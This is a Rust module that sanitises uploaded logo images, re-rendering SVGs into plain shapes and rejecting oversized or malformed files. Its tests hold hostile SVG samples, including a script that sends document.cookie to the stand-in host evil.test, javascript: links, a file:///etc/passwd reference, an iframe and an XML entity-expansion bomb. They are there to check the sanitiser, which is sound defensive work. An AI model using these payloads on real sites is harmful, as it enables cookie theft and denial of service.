// SPDX-License-Identifier: GPL-3.0-or-later
//! A logo someone picked, made safe to keep, to show and to send on.

use std::sync::Arc;

use base64::Engine as _;
use base64::engine::general_purpose::STANDARD;
use usvg::{ImageHrefResolver, Options, Tree, WriteOptions, fontdb};

use crate::doc::Logo;

pub const MAX: usize = 1024 * 1024;
/// A small file can unpack into a picture that fills the memory.
const MAX_SIDE: u32 = 6000;

/// Check a PNG, JPG or SVG. An SVG is drawn again from its shapes: only those are
/// kept, so scripts, event handlers and links to other files have no way through.
pub fn clean(bytes: &[u8]) -> Result<Logo, String> {
    if bytes.len() > MAX {
        return Err("This file is over 1 MB. Use a smaller one.".into());
    }
    let keep = |ext: &str, b: &[u8]| Logo {
        ext: ext.into(),
        data: STANDARD.encode(b),
    };
    let picture = if bytes.starts_with(b"\x89PNG\r\n\x1a\n") {
        Some(("png", image::ImageFormat::Png))
    } else if bytes.starts_with(b"\xff\xd8\xff") {
        Some(("jpg", image::ImageFormat::Jpeg))
    } else {
        None
    };
    if let Some((ext, format)) = picture {
        let broken = |_| "This picture is damaged. Try saving it again.".to_string();
        let read = || image::ImageReader::with_format(std::io::Cursor::new(bytes), format);
        let (w, h) = read().into_dimensions().map_err(broken)?;
        if w > MAX_SIDE || h > MAX_SIDE {
            return Err(format!(
                "This picture is {w} by {h} pixels. Use one up to {MAX_SIDE} wide and high."
            ));
        }
        read().decode().map_err(broken)?;
        return Ok(keep(ext, bytes));
    }
    Ok(keep("svg", redraw(bytes)?.as_bytes()))
}

fn redraw(bytes: &[u8]) -> Result<String, String> {
    let not = || "Use a PNG, JPG or SVG file.".to_string();
    // gzip (.svgz) is refused with the rest: it could unpack into anything.
    let text = std::str::from_utf8(bytes).map_err(|_| not())?;
    if !text.contains("<svg") {
        return Err(not());
    }
    let mut fonts = fontdb::Database::new();
    fonts.load_system_fonts();
    let options = Options {
        fontdb: Arc::new(fonts),
        // Pictures inside the file only, and never another SVG with its own.
        image_href_resolver: ImageHrefResolver {
            resolve_data: Box::new(|mime, data, _| match mime {
                "image/png" => Some(usvg::ImageKind::PNG(data)),
                "image/jpg" | "image/jpeg" => Some(usvg::ImageKind::JPEG(data)),
                _ => None,
            }),
            resolve_string: Box::new(|_, _| None),
        },
        ..Default::default()
    };
    let tree = Tree::from_str(text, &options)
        .map_err(|_| "This SVG can't be read. Try saving it as a PNG.".to_string())?;
    if tree.root().children().is_empty() {
        return Err("Nothing in this SVG can be drawn. Try saving it as a PNG.".into());
    }
    let out = tree.to_string(&WriteOptions::default());
    if out.len() > 4 * MAX {
        return Err("This SVG is too detailed. Try saving it as a PNG.".into());
    }
    Ok(out)
}

#[cfg(test)]
mod tests {
    use super::*;

    fn svg(inner: &str) -> String {
        format!(
            r#"<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" viewBox="0 0 40 20" onload="alert(1)">{inner}</svg>"#
        )
    }

    fn cleaned(s: &str) -> String {
        String::from_utf8(STANDARD.decode(clean(s.as_bytes()).unwrap().data).unwrap()).unwrap()
    }

    #[test]
    fn a_hostile_svg_comes_out_as_shapes_only() {
        let bad = svg(r##"
            <script>fetch("https://evil.test/"+document.cookie)</script>
            <style>@import url("https://evil.test/a.css"); rect { fill: url(https://evil.test/p.svg#x) }</style>
            <rect width="10" height="10" fill="#ff0000" onclick="alert(2)"/>
            <image href="https://evil.test/track.png" width="5" height="5"/>
            <image xlink:href="file:///etc/passwd" width="5" height="5"/>
            <image href="data:image/svg+xml;base64,PHN2ZyB4bWxucz0iaHR0cDovL3d3dy53My5vcmcvMjAwMC9zdmciPjxzY3JpcHQ+YWxlcnQoMSk8L3NjcmlwdD48L3N2Zz4=" width="5" height="5"/>
            <use href="https://evil.test/sprite.svg#a"/>
            <a href="javascript:alert(3)"><circle cx="20" cy="10" r="5"/></a>
            <foreignObject width="40" height="20"><iframe xmlns="http://www.w3.org/1999/xhtml" src="https://evil.test"/></foreignObject>
            <animate attributeName="href" values="javascript:alert(4)"/>
            <set attributeName="onmouseover" to="alert(5)"/>"##);
        let out = cleaned(&bad);
        for word in [
            "script", "evil", "onload", "onclick", "onmouse", "passwd", "import", "foreign",
            "iframe", "animate", "alert", "<use", "<image", "<a", "<style",
        ] {
            assert!(!out.contains(word), "{word} in {out}");
        }
        assert!(out.contains("<path"), "the shapes are still there: {out}");
        // Cleaning it again changes nothing that matters.
        assert!(cleaned(&out).contains("<path"));
    }

    #[test]
    fn entities_that_multiply_and_shapes_that_repeat_themselves_end() {
        let bomb = format!(
            "<!DOCTYPE svg [<!ENTITY a \"{0}\"><!ENTITY b \"{1}\"><!ENTITY c \"{2}\"><!ENTITY d \"{3}\"><!ENTITY e \"{4}\">]>{5}",
            "x".repeat(100),
            "&a;".repeat(100),
            "&b;".repeat(100),
            "&c;".repeat(100),
            "&d;".repeat(100),
            svg("<text>&e;</text>")
        );
        let _ = clean(bomb.as_bytes());
        let _ = clean(svg(r##"<g id="a"><use href="#a"/></g><use href="#a"/>"##).as_bytes());
    }

    #[test]
    fn only_pictures_of_a_sane_size_are_taken() {
        for bad in [
            &b"GIF89a"[..],
            b"",
            b"%PDF-1.4",
            b"<html><body>hello</body></html>",
            b"\x1f\x8b\x08",
            b"\x89PNG\r\n\x1a\nrubbish",
        ] {
            assert!(clean(bad).is_err());
        }
        assert!(clean(&vec![0; MAX + 1]).unwrap_err().contains("1 MB"));
        assert!(clean(svg("").as_bytes()).is_err(), "nothing to draw");
        let png = |w, h| {
            let mut b = vec![];
            image::DynamicImage::new_luma8(w, h)
                .write_to(&mut std::io::Cursor::new(&mut b), image::ImageFormat::Png)
                .unwrap();
            b
        };
        assert_eq!(clean(&png(40, 20)).unwrap().ext, "png");
        assert!(clean(&png(7000, 1)).unwrap_err().contains("7000 by 1"));
        // Cut off half way.
        let whole = png(400, 200);
        assert!(clean(&whole[..whole.len() / 2]).is_err());
    }
}
